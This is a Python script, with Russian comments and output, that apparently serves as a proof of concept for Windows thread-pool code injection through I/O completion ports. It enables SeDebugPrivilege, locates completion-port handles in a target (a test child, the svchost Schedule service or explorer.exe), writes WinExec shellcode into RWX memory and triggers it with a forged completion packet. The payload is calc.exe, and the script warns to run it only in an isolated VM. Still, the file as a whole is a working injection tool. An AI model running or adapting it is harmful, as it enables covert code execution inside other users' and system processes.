import argparse
import ctypes
import ctypes.wintypes as wt
import json
import os
import struct
import subprocess
import sys
import time

sys.stdout.reconfigure(encoding="utf-8", errors="replace")

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
ntdll = ctypes.WinDLL("ntdll")
k32.GetCurrentProcess.restype = wt.HANDLE

k32.VirtualAllocEx.argtypes = [wt.HANDLE, wt.LPVOID, ctypes.c_size_t, wt.DWORD, wt.DWORD]
k32.VirtualAllocEx.restype = wt.LPVOID
k32.WriteProcessMemory.argtypes = [wt.HANDLE, wt.LPVOID, wt.LPCVOID, ctypes.c_size_t,
                                   ctypes.POINTER(ctypes.c_size_t)]
k32.ReadProcessMemory.argtypes = [wt.HANDLE, wt.LPCVOID, wt.LPVOID, ctypes.c_size_t,
                                  ctypes.POINTER(ctypes.c_size_t)]
k32.DuplicateHandle.argtypes = [wt.HANDLE, wt.HANDLE, wt.HANDLE, ctypes.POINTER(wt.HANDLE),
                                wt.DWORD, wt.BOOL, wt.DWORD]
k32.PostQueuedCompletionStatus.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_size_t, ctypes.c_void_p]
k32.CreateIoCompletionPort.argtypes = [wt.HANDLE, wt.HANDLE, ctypes.c_size_t, wt.DWORD]
k32.CreateIoCompletionPort.restype = wt.HANDLE


class UNICODE_STRING(ctypes.Structure):
    _fields_ = [("Length", wt.USHORT), ("MaximumLength", wt.USHORT), ("Buffer", wt.LPWSTR)]


class OBJECT_ATTRIBUTES(ctypes.Structure):
    _fields_ = [("Length", wt.ULONG), ("RootDirectory", wt.HANDLE),
                ("ObjectName", ctypes.POINTER(UNICODE_STRING)), ("Attributes", wt.ULONG),
                ("SecurityDescriptor", ctypes.c_void_p),
                ("SecurityQualityOfService", ctypes.c_void_p)]


class CLIENT_ID(ctypes.Structure):
    _fields_ = [("UniqueProcess", wt.HANDLE), ("UniqueThread", wt.HANDLE)]


def enable_debug_privilege():
    advapi = ctypes.WinDLL("advapi32", use_last_error=True)

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", wt.DWORD), ("HighPart", wt.LONG)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", wt.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("PrivilegeCount", wt.DWORD), ("Privileges", LUID_AND_ATTRIBUTES * 1)]

    advapi.OpenProcessToken.argtypes = [wt.HANDLE, wt.DWORD, ctypes.POINTER(wt.HANDLE)]
    advapi.OpenProcessToken.restype = wt.BOOL
    advapi.LookupPrivilegeValueW.argtypes = [wt.LPCWSTR, wt.LPCWSTR, ctypes.POINTER(LUID)]
    advapi.LookupPrivilegeValueW.restype = wt.BOOL
    advapi.AdjustTokenPrivileges.argtypes = [wt.HANDLE, wt.BOOL,
                                             ctypes.POINTER(TOKEN_PRIVILEGES),
                                             wt.DWORD, ctypes.c_void_p, ctypes.c_void_p]
    advapi.AdjustTokenPrivileges.restype = wt.BOOL

    token = wt.HANDLE(0)
    if not advapi.OpenProcessToken(k32.GetCurrentProcess(), 0x28, ctypes.byref(token)):
        return False
    luid = LUID()
    if not advapi.LookupPrivilegeValueW(None, "SeDebugPrivilege", ctypes.byref(luid)):
        k32.CloseHandle(token)
        return False
    tp = TOKEN_PRIVILEGES()
    tp.PrivilegeCount = 1
    tp.Privileges[0].Luid = luid
    tp.Privileges[0].Attributes = 0x2
    ok = advapi.AdjustTokenPrivileges(token, False, ctypes.byref(tp), 0, None, None)
    err = ctypes.get_last_error()
    k32.CloseHandle(token)
    return bool(ok) and err != 1300


def nt_open(pid, access):
    oa = OBJECT_ATTRIBUTES()
    oa.Length = ctypes.sizeof(OBJECT_ATTRIBUTES)
    cid = CLIENT_ID(wt.HANDLE(pid), None)
    h = wt.HANDLE(0)
    st = ntdll.NtOpenProcess(ctypes.byref(h), wt.DWORD(access),
                             ctypes.byref(oa), ctypes.byref(cid))
    return (h.value if (st == 0 and h.value) else None), st


def system_handles():
    size = 1 << 20
    while True:
        buf = ctypes.create_string_buffer(size)
        ret = wt.ULONG(0)
        st = ntdll.NtQuerySystemInformation(64, buf, size, ctypes.byref(ret))
        if (st & 0xFFFFFFFF) == 0xC0000004:
            size = max(ret.value + 0x10000, size * 2)
            continue
        return (st & 0xFFFFFFFF), buf.raw[:ret.value]


def type_index_of_own_port():
    own = k32.CreateIoCompletionPort(wt.HANDLE(-1), None, 0, 0)
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    off = 16
    for _ in range(count):
        pid = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        typ = struct.unpack_from("<H", data, off + 30)[0]
        if pid == os.getpid() and h == own:
            return typ
        off += 40
    return None


def ports_of(pid, ti):
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    out = []
    off = 16
    for _ in range(count):
        p = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        t = struct.unpack_from("<H", data, off + 30)[0]
        if p == pid and t == ti:
            out.append(h)
        off += 40
    return out


def find_process(name):
    out = subprocess.check_output(["tasklist", "/fo", "csv", "/nh"], text=True,
                                  encoding="cp866", errors="ignore")
    for line in out.splitlines():
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 2 and parts[0].lower() == name.lower():
            return int(parts[1])
    return None


def find_svchost(service):
    out = subprocess.check_output(["tasklist", "/svc", "/fo", "csv", "/nh"], text=True,
                                  encoding="cp866", errors="ignore")
    for line in out.splitlines():
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 3 and parts[0].lower() == "svchost.exe" and service.lower() in parts[2].lower():
            return int(parts[1])
    return None


def process_alive(pid):
    out = subprocess.run(["tasklist", "/fi", "PID eq %d" % pid], capture_output=True,
                         text=True, encoding="cp866", errors="ignore").stdout
    return str(pid) in out


def find_calc():
    """Return [{pid, ppid}] for calc.exe; wmic first, PowerShell fallback."""
    result = []
    try:
        out = subprocess.check_output(
            ["wmic", "process", "where", "name='calc.exe'", "get",
             "ProcessId,ParentProcessId", "/format:csv"],
            text=True, encoding="utf-8", errors="ignore")
        for line in out.splitlines():
            line = line.strip()
            if not line or line.lower().startswith("node,"):
                continue
            parts = [p.strip() for p in line.split(",")]
            if len(parts) >= 3:
                try:
                    result.append({"ppid": int(parts[1]), "pid": int(parts[2])})
                except ValueError:
                    pass
        if result:
            return result
    except Exception:
        pass

    ps = ("Get-CimInstance Win32_Process -Filter \"Name='calc.exe'\" | "
          "Select-Object ProcessId,ParentProcessId | ConvertTo-Json -Compress")
    try:
        out = subprocess.check_output(["powershell", "-NoProfile", "-Command", ps],
                                      text=True, encoding="utf-8", errors="ignore").strip()
        if not out:
            return []
        data = json.loads(out)
        if isinstance(data, dict):
            data = [data]
        return [{"pid": int(x["ProcessId"]), "ppid": int(x["ParentProcessId"])} for x in data]
    except Exception:
        return result


def wait_for_calc(parent_pid, timeout=6):
    deadline = time.time() + timeout
    seen = []
    while time.time() < deadline:
        procs = find_calc()
        for p in procs:
            if p not in seen:
                seen.append(p)
            if p["ppid"] == parent_pid:
                return p, seen
        time.sleep(0.5)
    return None, seen


def victim_child():
    WORK_CB = ctypes.CFUNCTYPE(None, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    k32.CreateThreadpoolWork.argtypes = [WORK_CB, ctypes.c_void_p, ctypes.c_void_p]
    k32.CreateThreadpoolWork.restype = ctypes.c_void_p
    k32.SubmitThreadpoolWork.argtypes = [ctypes.c_void_p]

    port = k32.CreateIoCompletionPort(wt.HANDLE(-1), None, 0, 0)

    @WORK_CB
    def callback(instance, context, work):
        time.sleep(0.05)

    work = k32.CreateThreadpoolWork(callback, None, None)
    for _ in range(4):
        k32.SubmitThreadpoolWork(work)
    print("READY %d" % os.getpid(), flush=True)
    time.sleep(120)


def build_shellcode(winexec_addr, cmd_addr):
    # mov rax, WinExec; mov rcx, cmd; mov edx, 1; sub rsp, 0x28;
    # call rax; add rsp, 0x28; ret
    return (b"\x48\xB8" + struct.pack("<Q", winexec_addr) +
            b"\x48\xB9" + struct.pack("<Q", cmd_addr) +
            b"\xBA\x01\x00\x00\x00" +
            b"\x48\x83\xEC\x28" +
            b"\xFF\xD0" +
            b"\x48\x83\xC4\x28" +
            b"\xC3")


def main():
    ap = argparse.ArgumentParser(description="Демонстрация исполнения кода через IOCP")
    ap.add_argument("--target", choices=["victim", "svchost", "explorer"], default="victim",
                    help="victim — тестовая жертва в текущей сессии; svchost — служба Schedule; "
                         "explorer — пользовательская сессия")
    ap.add_argument("--victim-child", action="store_true", help=argparse.SUPPRESS)
    args = ap.parse_args()

    if args.victim_child:
        victim_child()
        return

    print("=== Демонстрация: исполнение кода через IOCP ===")
    print("Только изолированная ВМ. Скрипт открывает чужой процесс и пишет в память.\n")

    child = None
    if args.target == "victim":
        child = subprocess.Popen([sys.executable, os.path.abspath(__file__), "--victim-child"],
                                 stdout=subprocess.PIPE, text=True, encoding="utf-8", bufsize=1)
        line = child.stdout.readline().strip()
        if not line.startswith("READY "):
            print("Не удалось запустить жертву:", line)
            return
        pid = int(line.split()[1])
        target_name = "python.exe (тестовая жертва с IOCP)"
    elif args.target == "svchost":
        pid = find_svchost("Schedule")
        target_name = "svchost.exe (служба Schedule)"
    else:
        pid = find_process("explorer.exe")
        target_name = "explorer.exe"

    if not pid:
        print("Цель не найдена.")
        return

    print("Цель: %s, PID %d" % (target_name, pid))
    if args.target != "victim":
        print("SeDebugPrivilege:", "OK" if enable_debug_privilege() else "не включилась, пробуем без неё")

    ti = type_index_of_own_port()
    ports = ports_of(pid, ti)
    print("IoCompletion-портов у цели:", len(ports), [hex(h) for h in ports])
    if not ports:
        print("У цели нет портов IoCompletion — демонстрация невозможна.")
        return

    hproc, st = nt_open(pid, 0x478)
    if not hproc:
        print("NtOpenProcess(0x478) не удался: 0x%08X" % (st & 0xFFFFFFFF))
        return
    print("NtOpenProcess(0x478): OK")

    code_addr = k32.VirtualAllocEx(hproc, None, 0x1000, 0x3000, 0x40)
    if not code_addr:
        print("VirtualAllocEx не удался:", ctypes.get_last_error())
        return
    code_val = ctypes.cast(code_addr, ctypes.c_void_p).value
    cmd_addr = code_val + 0x100
    ctx_addr = code_val + 0x200

    winexec = ctypes.cast(k32.WinExec, ctypes.c_void_p).value
    shellcode = build_shellcode(winexec, cmd_addr)
    written = ctypes.c_size_t(0)
    k32.WriteProcessMemory(hproc, code_addr, shellcode, len(shellcode), ctypes.byref(written))
    cmd = b"C:\\Windows\\System32\\calc.exe\x00"
    k32.WriteProcessMemory(hproc, ctypes.c_void_p(cmd_addr), cmd, len(cmd), ctypes.byref(written))

    ctx = bytearray(0x48)
    struct.pack_into("<Q", ctx, 0x38, code_val)
    buf = (ctypes.c_char * len(ctx)).from_buffer(ctx)
    k32.WriteProcessMemory(hproc, ctypes.c_void_p(ctx_addr), buf, len(ctx), ctypes.byref(written))
    print("Записали shellcode и TP_DIRECT: callback @ 0x%x, WinExec @ 0x%x" % (code_val, winexec))

    found = None
    seen = []
    for h in ports:
        dup = wt.HANDLE(0)
        if not k32.DuplicateHandle(hproc, wt.HANDLE(h), k32.GetCurrentProcess(),
                                   ctypes.byref(dup), 0, False, 0x0002):
            print("  порт 0x%x: DuplicateHandle не удался" % h)
            continue
        ok = k32.PostQueuedCompletionStatus(dup, 0, ctx_addr, None)
        print("  порт 0x%x: PostQueuedCompletionStatus %s" % (h, "OK" if ok else "FAIL"))
        if not ok:
            continue
        print("  ждём calc.exe...")
        found, seen = wait_for_calc(pid, timeout=4)
        if found:
            break

    print()
    if found:
        print("calc.exe PID %d, родитель PID %d (%s)" % (found["pid"], found["ppid"], target_name))
        print("РЕЗУЛЬТАТ: УСПЕХ — calc.exe создан процессом-целью.")
        print("Это значит, что код исполнился в пуле потоков цели, а не в инъекторе.")
    else:
        print("calc.exe с родителем-целью не найден.")
        if seen:
            print("Найденные calc.exe:", seen)
            print("Если родитель не цель — возможно, сработала UWP-заглушка калькулятора.")
        print("Цель жива:", process_alive(pid))
        print("РЕЗУЛЬТАТ: НЕ УСПЕХ.")
        print("Проверьте: права администратора, SeDebugPrivilege, базу kernel32/ASLR, "
              "что цель — x64 и у неё есть IOCP.")

    if child is not None:
        print("\nЖертва и calc оставлены для проверки; закройте их вручную.")


if __name__ == "__main__":
    main()
